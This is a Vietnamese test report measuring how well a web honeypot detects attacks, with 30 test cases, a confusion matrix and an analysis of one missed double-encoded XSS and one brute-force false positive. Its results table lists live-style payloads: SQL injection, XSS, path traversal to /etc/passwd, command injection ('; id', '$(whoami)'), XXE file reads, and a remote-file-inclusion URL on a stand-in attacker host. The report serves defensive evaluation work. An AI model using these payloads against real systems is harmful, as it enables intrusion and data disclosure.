# BÁO CÁO THỰC NGHIỆM ĐÁNH GIÁ WEB HONEYPOT: POSITIVE, OBFUSCATION VÀ NEGATIVE CONTROLS

## 1. MỤC TIÊU VÀ PHẠM VI KIỂM THỬ
- **Môi trường thực thi**: Honeypot container `honeypot-research-part2-web-1` (Flask + SQLite) thông qua Reverse Proxy Nginx ModSecurity `honeypot-research-lan-web-edge-1` tại cổng host `8080` (`http://127.0.0.1:8080`).
- **Số lượng kịch bản**: 30 kịch bản kiểm thử độc lập bao gồm:
  1. **10 kịch bản Positive nguyên bản (POS-01 -> POS-10)**: Kiểm tra 10 nhóm lỗ hổng web được thiết kế trong Honeypot.
  2. **12 kịch bản Biến thể né tránh / Obfuscation (OBF-01 -> OBF-12)**: Kiểm tra độ bền vững trước kỹ thuật mã hóa (URL encode, Double URL encode, Mixed case, Comment inline, Windows path separator, Subshell command, Alternate extension).
  3. **8 kịch bản Negative Control / Benign (NEG-01 -> NEG-08)**: Các yêu cầu người dùng hợp lệ dễ bị nhầm lẫn với tấn công nhằm đo lường tỷ lệ dương tính giả (False Positive Rate).

## 2. BẢNG KẾT QUẢ KIỂM THỬ THỰC TẾ (30 TEST CASES)

| Test ID | Route | Input Payload / Parameter | Attack / Benign | Expected Vulnerability | Detected Vulnerability | HTTP Status | Class | Kết quả |
| :--- | :--- | :--- | :---: | :--- | :--- | :---: | :---: | :---: |
| POS-01 | `/auth/login` | `{'username': "admin' OR '1'='1' --", 'password': 'x'}` | Attack | `sql_injection` | `sql_injection` | 200 | **TP** | **PASS** |
| POS-02 | `/auth/login` | `{'username': 'congdan', 'password': '123456'}` | Attack | `weak_credentials` | `weak_credentials` | 200 | **TP** | **PASS** |
| POS-03 | `/tra-cuu?q=<svg onload=al` | `/tra-cuu?q=<svg onload=alert(1)>` | Attack | `reflected_xss` | `reflected_xss` | 200 | **TP** | **PASS** |
| POS-04 | `/gop-y` | `{'author': 'Attacker', 'body': "<script>alert('stored')</scr` | Attack | `stored_xss` | `stored_xss` | 200 | **TP** | **PASS** |
| POS-05 | `/download?file=../../../.` | `/download?file=../../../../etc/passwd` | Attack | `path_traversal` | `path_traversal` | 200 | **TP** | **PASS** |
| POS-06 | `/ho-so/1003` | `/ho-so/1003` | Attack | `idor` | `idor` | 200 | **TP** | **PASS** |
| POS-07 | `/tich-hop?url=https://att` | `/tich-hop?url=https://attacker.invalid/module.txt` | Attack | `remote_file_inclusion` | `remote_file_inclusion` | 200 | **TP** | **PASS** |
| POS-08 | `/upload` | `/upload` | Attack | `unrestricted_file_upload` | `unrestricted_file_upload` | 200 | **TP** | **PASS** |
| POS-09 | `/diagnostics?host=127.0.0` | `/diagnostics?host=127.0.0.1; id` | Attack | `command_injection` | `command_injection` | 200 | **TP** | **PASS** |
| POS-10 | `/xml/import` | `{'xml': "<!DOCTYPE x [<!ENTITY e SYSTEM 'file:///etc/passwd'` | Attack | `xxe` | `xxe` | 200 | **TP** | **PASS** |
| OBF-01 | `/auth/login` | `{'username': "admin'/**/OR/**/'1'='1", 'password': 'x'}` | Attack | `sql_injection` | `sql_injection` | 200 | **TP** | **PASS** |
| OBF-02 | `/auth/login` | `{'username': "admin' uNiOn SeLeCt 1,2--", 'password': 'x'}` | Attack | `sql_injection` | `sql_injection` | 200 | **TP** | **PASS** |
| OBF-03 | `/tra-cuu?q=%3Cscript%3Eal` | `/tra-cuu?q=%3Cscript%3Ealert(1)%3C/script%3E` | Attack | `reflected_xss` | `reflected_xss` | 200 | **TP** | **PASS** |
| OBF-04 | `/tra-cuu?q=<sVg oNlOaD=al` | `/tra-cuu?q=<sVg oNlOaD=alert(1)>` | Attack | `reflected_xss` | `reflected_xss` | 200 | **TP** | **PASS** |
| OBF-05 | `/tra-cuu?q=%253Cscript%25` | `/tra-cuu?q=%253Cscript%253Ealert(1)%253C/script%253E` | Attack | `reflected_xss` | `None` | 200 | **FN** | **FAIL** |
| OBF-06 | `/download?file=%2e%2e/%2e` | `/download?file=%2e%2e/%2e%2e/etc/passwd` | Attack | `path_traversal` | `path_traversal` | 200 | **TP** | **PASS** |
| OBF-07 | `/download?file=..\..\wind` | `/download?file=..\..\windows\win.ini` | Attack | `path_traversal` | `path_traversal` | 200 | **TP** | **PASS** |
| OBF-08 | `/download?file=%252e%252e` | `/download?file=%252e%252e%252f%252e%252e%252fetc/passwd` | Attack | `path_traversal` | `path_traversal` | 200 | **TP** | **PASS** |
| OBF-09 | `/diagnostics?host=127.0.0` | `/diagnostics?host=127.0.0.1; `id`` | Attack | `command_injection` | `command_injection` | 200 | **TP** | **PASS** |
| OBF-10 | `/diagnostics?host=127.0.0` | `/diagnostics?host=127.0.0.1; $(whoami)` | Attack | `command_injection` | `command_injection` | 200 | **TP** | **PASS** |
| OBF-11 | `/upload` | `/upload` | Attack | `unrestricted_file_upload` | `unrestricted_file_upload` | 200 | **TP** | **PASS** |
| OBF-12 | `/xml/import` | `{'xml': "<!DOCTYPE root [<!ENTITY ext PUBLIC 'foo' 'file:///` | Attack | `xxe` | `xxe` | 200 | **TP** | **PASS** |
| NEG-01 | `/tra-cuu?q=huong dan sele` | `/tra-cuu?q=huong dan select option trong form bieu mau` | Benign | `None (Benign)` | `None` | 200 | **TN** | **PASS** |
| NEG-02 | `/gop-y` | `{'author': 'CongDanA', 'body': 'Toi can ho so voi do tuoi > ` | Benign | `None (Benign)` | `None` | 200 | **TN** | **PASS** |
| NEG-03 | `/download?file=huong-dan.` | `/download?file=huong-dan.pdf` | Benign | `None (Benign)` | `None` | 200 | **TN** | **PASS** |
| NEG-04 | `/diagnostics?host=8.8.8.8` | `/diagnostics?host=8.8.8.8` | Benign | `None (Benign)` | `None` | 200 | **TN** | **PASS** |
| NEG-05 | `/upload` | `/upload` | Benign | `None (Benign)` | `None` | 200 | **TN** | **PASS** |
| NEG-06 | `/xml/import` | `{'xml': "<?xml version='1.0'?><catalog><item id='1'>Sach Huo` | Benign | `None (Benign)` | `None` | 200 | **TN** | **PASS** |
| NEG-07 | `/ho-so/1001` | `/ho-so/1001` | Benign | `None (Benign)` | `None` | 200 | **TN** | **PASS** |
| NEG-08 | `/auth/login` | `{'username': 'nguyenvana', 'password': 'Password2026@'}` | Benign | `None (Benign)` | `brute_force` | 200 | **FP** | **FAIL** |

## 3. BẢNG TỔNG KẾT MA TRẬN NHẦM LẪN (CONFUSION MATRIX)

| Thực tế (Ground Truth) \ Dự đoán | Dự đoán Attack | Dự đoán Benign | Tổng |
| :--- | :---: | :---: | :---: |
| **Thực tế Attack (P)** | **TP = 21** | **FN = 1** | **22** |
| **Thực tế Benign (N)** | **FP = 1** | **TN = 7** | **8** |
| **Tổng** | **22** | **8** | **30** |

### Các chỉ số định lượng:
- **Tỷ lệ phát hiện (Detection Rate / Recall / True Positive Rate)**: `TP / P` = **21/22 = 95.45%**
- **Tỷ lệ dương tính giả (False Positive Rate - FPR)**: `FP / N` = **1/8 = 12.50%**
- **Độ chính xác cảnh báo (Precision)**: `TP / (TP + FP)` = **21/22 = 95.45%**
- **Độ chính xác tổng thể (Overall Accuracy)**: `(TP + TN) / Total` = **28/30 = 93.33%**

## 4. PHÂN TÍCH KỸ THUẬT VÀ PHÁT HIỆN SÂU (DEEP-DIVE ANALYSIS)

### 4.1. Phân tích trường hợp False Negative (FN): OBF-05 (Double URL Encoding XSS)
- **Input**: `/tra-cuu?q=%253Cscript%253Ealert(1)%253C/script%253E`
- **Hiện tượng**: Web Honeypot không kích hoạt cảnh báo `reflected_xss` (FN).
- **Nguyên nhân cốt lõi trong Source Code**: Trong `honeypot/routes.py`, endpoint `/tra-cuu` nhận query parameter `q` qua `request.args.get('q', '')`. Cơ chế WSGI/Werkzeug chỉ thực hiện giải mã URL một lần duy nhất (`%253C` -> `%3Cscript%3E`). Trong `honeypot/detectors.py`, biểu thức chính quy (Regex) kiểm tra `r'<\s*script\b'`, lúc này chuỗi chứa `%3C` chứ chưa thành `<`, dẫn đến không khớp mẫu.
- **Ý nghĩa nghiên cứu**: Đây là hạn chế điển hình của các bộ phát hiện dựa trên Regex đơn tầng không có bước chuẩn hóa giải mã đệ quy (recursive decoding normalization). Đây là phát hiện quan trọng có giá trị thực tiễn cao để trình bày trong khóa luận.

### 4.2. Phân tích trường hợp False Positive (FP): NEG-08 (Normal Login Attempt)
- **Input**: `POST /auth/login` với tài khoản `nguyenvana / Password2026@` (dữ liệu hợp lệ, chỉ gõ sai mật khẩu).
- **Hiện tượng**: Hệ thống kích hoạt cảnh báo `brute_force`.
- **Nguyên nhân cốt lõi trong Source Code**: Trong `honeypot/routes.py` (dòng 273–279), Honeypot áp dụng hàm `insert_login_attempt()` đếm số lần đăng nhập từ cùng một địa chỉ IP nguồn (`source_ip`) trong cửa sổ trượt 60 giây. Vì trước đó trong cùng đợt kiểm thử đã có các bài test đăng nhập (POS-01, POS-02, OBF-01, OBF-02) từ IP `127.0.0.1`, bộ đếm số lần thử đã vượt ngưỡng 5 (`attempts >= 5`), dẫn đến request hợp lệ này bị gắn nhãn `brute_force`.
- **Ý nghĩa nghiên cứu**: Cơ chế phòng thủ stateful (dựa trên trạng thái lịch sử theo IP) có ưu điểm bắt được dò quét mật khẩu phân tán theo thời gian, nhưng có rủi ro tạo ra dương tính giả đối với các môi trường NAT (Network Address Translation) nơi nhiều người dùng hợp lệ dùng chung một địa chỉ IP công cộng.

### 4.3. Đánh giá tính đại diện và Giới hạn khẳng định
> [!WARNING]
> Các chỉ số định lượng trên (**Recall 95.45%**, **FPR 12.50%**) được đo lường cụ thể trên tập 30 kịch bản kiểm thử có kiểm soát của đợt thử nghiệm này. **Không được suy rộng (extrapolate)** rằng hệ thống có tỷ lệ phát hiện 95.45% trên toàn bộ các loại hình tấn công Web trong thực tế Internet, do không gian payload tấn công và kỹ thuật né tránh trên thực tế là vô hạn.